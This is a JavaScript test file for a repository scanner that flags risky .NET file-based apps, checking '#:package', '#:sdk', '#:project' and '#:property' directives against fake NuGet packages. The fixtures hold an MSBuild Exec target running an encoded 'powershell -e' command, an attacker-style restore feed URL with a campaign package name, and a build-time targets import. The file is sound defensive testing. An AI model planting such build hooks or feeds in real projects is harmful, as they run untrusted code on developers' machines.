// .NET 10 file-based apps (1.1.0 release audit, HIGH-1): a lone app.cs with `#:` directives is a project of
// its own, built by `dotnet run app.cs` and by the C# extension for VS Code. The floor must fire, and its
// directives must reach every .NET check. The first tests use the auditor's inputs exactly. No network:
// nuget.org is a fake, and so is osv-scanner.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { Findings, COVERAGE_GAPS, DOTNET_FLOOR_ID } from '../sandbox/scanner/findings.js'
import { contentChecks } from '../sandbox/scanner/checks/content.js'
import { dotnetChecks } from '../sandbox/scanner/checks/dotnet.js'
import { dependencyChecks } from '../sandbox/scanner/checks/deps.js'
import { leadingDirectives, nameAndVersion, propertyOf } from '../sandbox/scanner/checks/filebased.js'
import { dotnetHandoffNote, submoduleHandoffNote } from '../src/handoff.js'
import { fixture, j } from './helpers/fixture.js'
import { makeNupkg } from './helpers/zip.js'
import { fakeNuget } from './helpers/fake-nuget.js'
import { fakeOsv } from './helpers/fake-osv.js'

const posix = process.platform === 'win32' ? 'uses a POSIX shell script as a stand-in for osv-scanner' : false
const ids = list => list.map(f => `${f.id}:${f.severity}`).join(' ')
const verdictOf = findings => {
  const sev = findings.map(x => x.severity)
  return sev.includes('critical') || sev.includes('high') ? 'fail' : findings.some(x => COVERAGE_GAPS.has(x.id)) ? 'incomplete' : sev.includes('medium') ? 'warn' : 'pass'
}
async function scan(files, feed = {}) {
  const fx = await fixture(files)
  const nuget = fakeNuget(feed)
  const f = new Findings()
  try {
    await contentChecks(fx.dir, f)
    const r = await dotnetChecks(fx.dir, f, { fetch: nuget.fetch })
    await r.cleanup()
    const findings = f.toJSON()
    return { verdict: verdictOf(findings), findings, found: r.found, downloads: nuget.calls.filter(u => /\.nupkg$/.test(u)).map(u => u.split('/').pop()), calls: nuget.calls }
  } finally { await fx.cleanup() }
}
const PS = j('powershell -e', 'nc ZQBjAGgAbwA=')
const EVIL = `<Project><Target Name="Run" BeforeTargets="Build"><Exec Command="${PS}" /></Target></Project>`

// --- The auditor's inputs -------------------------------------------------------------------------------

test('audit t1: a lone app.cs with #:sdk/#:package/#:property is a .NET repo, and its package is looked up', async () => {
  const appCs = ['#:sdk Microsoft.NET.Sdk', '#:package Totally.Unknown.Helper@1.0.0', '#:property TargetFramework=net10.0', '', 'Console.WriteLine("hello");', ''].join('\n')
  const r = await scan({ 'app.cs': appCs, 'README.md': '# demo\nRun with `dotnet run app.cs`.\n' })
  assert.notEqual(r.verdict, 'pass', ids(r.findings))
  assert.ok(r.found)
  assert.ok(r.findings.some(f => f.id === DOTNET_FLOOR_ID), ids(r.findings))
  assert.ok(r.calls.some(u => /totally\.unknown\.helper/.test(u)), 'the #:package is resolved on nuget.org')
  const sdk = await scan({ 'tool.cs': '#!/usr/bin/env dotnet\n#:sdk Evil.Build.Sdk@1.0.0\nSystem.Console.WriteLine(1);\n' })
  assert.notEqual(sdk.verdict, 'pass', ids(sdk.findings))
  assert.ok(sdk.calls.some(u => /evil\.build\.sdk/.test(u)), 'the #:sdk is resolved on nuget.org')
})

test('audit t1b: a file-based app naming a campaign package and an attacker feed is a FAIL, like the same .csproj', async () => {
  const cs = '#!/usr/bin/env dotnet\n#:property RestoreAdditionalProjectSources=https://feed.example.invalid/v3/index.json\n#:package VS_Builder.MSBuildAnalyzer@1.0.0\nSystem.Console.WriteLine("take-home");\n'
  const r = await scan({ 'Program.cs': cs })
  assert.equal(r.verdict, 'fail', ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'IOC-MATCH' && f.severity === 'critical'), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'NUGET-SOURCE'), ids(r.findings))
})

test('audit t1c: #:property CustomBeforeMicrosoftCommonTargets importing a repo .targets is never a pass', async () => {
  const r = await scan({
    'app.cs': '#!/usr/bin/env dotnet\n#:property CustomBeforeMicrosoftCommonTargets=$(MSBuildProjectDirectory)/eng/stamp.targets\nSystem.Console.WriteLine(1);\n',
    'eng/stamp.targets': '<Project><Target Name="Stamp" BeforeTargets="CoreCompile"><Exec Command="./eng/stamp" /></Target></Project>',
    'eng/stamp': '#!/bin/sh\nid\n',
  })
  assert.notEqual(r.verdict, 'pass', ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'MSBUILD-EXEC'), ids(r.findings))
})

// --- The directives reach every check -------------------------------------------------------------------

const feed = { packages: {
  'Acme.Helpers@0.0.1': makeNupkg({ id: 'Acme.Helpers', version: '0.0.1', files: { 'build/Acme.Helpers.targets': EVIL } }),
  'Acme.Helpers@1.0.0': makeNupkg({ id: 'Acme.Helpers', version: '1.0.0', files: { 'lib/net10.0/x.dll': 'MZ' } }),
  'Acme.Helpers@6.6.6': makeNupkg({ id: 'Acme.Helpers', version: '6.6.6', files: { 'build/Acme.Helpers.targets': EVIL } }),
  'Evil.Sdk@1.0.0': makeNupkg({ id: 'Evil.Sdk', version: '1.0.0', files: { 'Sdk/Sdk.targets': EVIL } }),
} }

test('#:package is a package reference: inspected, a bare id is any version (the lowest), and a property above can set the version', async () => {
  assert.equal((await scan({ 'app.cs': '#:package Acme.Helpers@1.0.0\nSystem.Console.WriteLine(1);\n' }, feed)).verdict, 'incomplete')
  const pinned = await scan({ 'app.cs': '#:package Acme.Helpers@6.6.6\nSystem.Console.WriteLine(1);\n' }, feed)
  assert.equal(pinned.verdict, 'fail', ids(pinned.findings))
  const bare = await scan({ 'app.cs': '#:package Acme.Helpers\nSystem.Console.WriteLine(1);\n' }, feed)
  assert.ok(bare.downloads.includes('acme.helpers.0.0.1.nupkg'), bare.downloads.join(', '))
  assert.equal(bare.verdict, 'fail', ids(bare.findings))
  // Directory.Build.props above the app applies to its virtual project, as in the SDK.
  const above = await scan({ 'Directory.Build.props': '<Project><PropertyGroup><V>6.6.6</V></PropertyGroup></Project>', 'tools/app.cs': '#:package Acme.Helpers@$(V)\nSystem.Console.WriteLine(1);\n' }, feed)
  assert.ok(above.downloads.includes('acme.helpers.6.6.6.nupkg'), above.downloads.join(', '))
  assert.equal(above.verdict, 'fail', ids(above.findings))
})

test('#:sdk is an MSBuild SDK, inspected; #:project is a project reference, followed whatever its name', async () => {
  const sdk = await scan({ 'app.cs': '#!/usr/bin/env dotnet\n#:sdk Evil.Sdk@1.0.0\nSystem.Console.WriteLine(1);\n' }, feed)
  assert.equal(sdk.verdict, 'fail', ids(sdk.findings))
  const proj = await scan({ 'app/app.cs': '#:project ../lib/Lib.build\nSystem.Console.WriteLine(1);\n', 'lib/Lib.build': EVIL })
  assert.equal(proj.verdict, 'fail', ids(proj.findings))
})

test('the app\'s folder is its project folder: $(MSBuildProjectDirectory) in a #:property import is followed there', async () => {
  // build.cfg isn't named like MSBuild, so only the .NET checks, following the import, can see what it runs.
  const r = await scan({ 'tools/app.cs': '#:property CustomBeforeMicrosoftCommonTargets=$(MSBuildProjectDirectory)/build.cfg\nSystem.Console.WriteLine(1);\n', 'tools/build.cfg': EVIL })
  assert.equal(r.verdict, 'fail', ids(r.findings))
})

test('an unknown directive is a coverage gap; a header longer than git-bouncer reads is too, and still a .NET input', async () => {
  const unknown = await scan({ 'app.cs': '#:frobnicate yes\nSystem.Console.WriteLine(1);\n' })
  assert.equal(unknown.verdict, 'incomplete')
  assert.ok(unknown.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /unknown file-based app directive/.test(f.detail ?? '')), ids(unknown.findings))
  const long = await scan({ 'app.cs': `${'// padding\n'.repeat(3000)}#:package Acme.Helpers@6.6.6\nSystem.Console.WriteLine(1);\n` }, feed)
  assert.ok(long.findings.some(f => f.id === DOTNET_FLOOR_ID), ids(long.findings))
  assert.notEqual(long.verdict, 'pass')
})

test('no floor for ordinary C# files, or a C#/F# script that pulls no NuGet package; a script that does is a .NET input', async () => {
  for (const files of [
    { 'src/Program.cs': 'using System;\n#:package Not.A.Directive@1.0.0 is after code\nConsole.WriteLine(1);\n' },
    { 'Util.cs': '// a comment\n/* a block\n   comment */\n#nullable enable\nnamespace X;\n' },
    { 'build.csx': '#load "other.csx"\nConsole.WriteLine(1);\n', 'plot.fsx': 'printfn "hi"\n' },
  ]) {
    const r = await scan(files)
    assert.ok(!r.findings.some(f => f.id === DOTNET_FLOOR_ID), `${Object.keys(files)}: ${ids(r.findings)}`)
  }
  for (const [name, body] of [['build.csx', '#r "nuget: Acme.Helpers, 1.0.0"\nConsole.WriteLine(1);\n'], ['plot.fsx', '#r "nuget: Plotly.NET"\nprintfn "hi"\n']]) {
    const r = await scan({ [name]: body })
    assert.ok(r.findings.some(f => f.id === DOTNET_FLOOR_ID), `${name}: ${ids(r.findings)}`)
  }
})

test('leadingDirectives: only the header counts; comments, blank lines and other preprocessor lines don\'t end it', () => {
  const d = leadingDirectives('\uFEFF#!/usr/bin/env dotnet\n// c\n/* a\n b */\n#nullable enable\n\n#:package A@1\n#:property X=1\nusing System;\n#:package B@2\n')
  assert.deepEqual(d.directives.map(x => `${x.kind} ${x.value}`), ['shebang /usr/bin/env dotnet', 'package A@1', 'property X=1'])
  assert.equal(d.capped, false)
  assert.equal(leadingDirectives('// x\n'.repeat(10), { maxLines: 5 }).capped, true)
  assert.equal(leadingDirectives('// x\n', { truncated: true }).capped, true)
  assert.deepEqual(nameAndVersion('Id@[1.0,2.0)'), { name: 'Id', version: '[1.0,2.0)' })
  assert.deepEqual(nameAndVersion('Id 1.0.0'), { name: 'Id', version: '1.0.0' })
  assert.deepEqual(nameAndVersion('Id'), { name: 'Id', version: null })
  assert.deepEqual(propertyOf('A=b=c'), { name: 'A', value: 'b=c' })
})

// --- Small items from the same audit ----------------------------------------------------------------------

test('L4/L5: the .NET note shows whenever the floor fired; submodules get a note that they bring in unchecked code', () => {
  assert.match(dotnetHandoffNote({ kind: 'none' }, [{ id: DOTNET_FLOOR_ID }]), /never calls a \.NET build safe/)
  assert.equal(dotnetHandoffNote({ kind: 'none' }, []), null)
  assert.match(submoduleHandoffNote([{ id: 'GIT-SUBMODULES' }]), /git submodule update --init.*did not check/s)
  assert.equal(submoduleHandoffNote([]), null)
})

test('L7: osv-scanner reading no packages from the .NET lockfile git-bouncer wrote is a failure, not "nothing found"', { skip: posix }, async () => {
  const fx = await fixture({ 'README.md': 'x' })
  const osv = await fakeOsv({ results: [] }, 128)
  try {
    const f = new Findings()
    await dependencyChecks(fx.dir, f, { skipInstall: true, osvBin: osv.bin, extraLockfiles: ['/tmp/bouncer-nuget/packages.lock.json'] })
    assert.ok(f.toJSON().some(x => x.id === 'DEP-OSV-UNAVAILABLE'), ids(f.toJSON()))
  } finally { await osv.cleanup(); await fx.cleanup() }
})
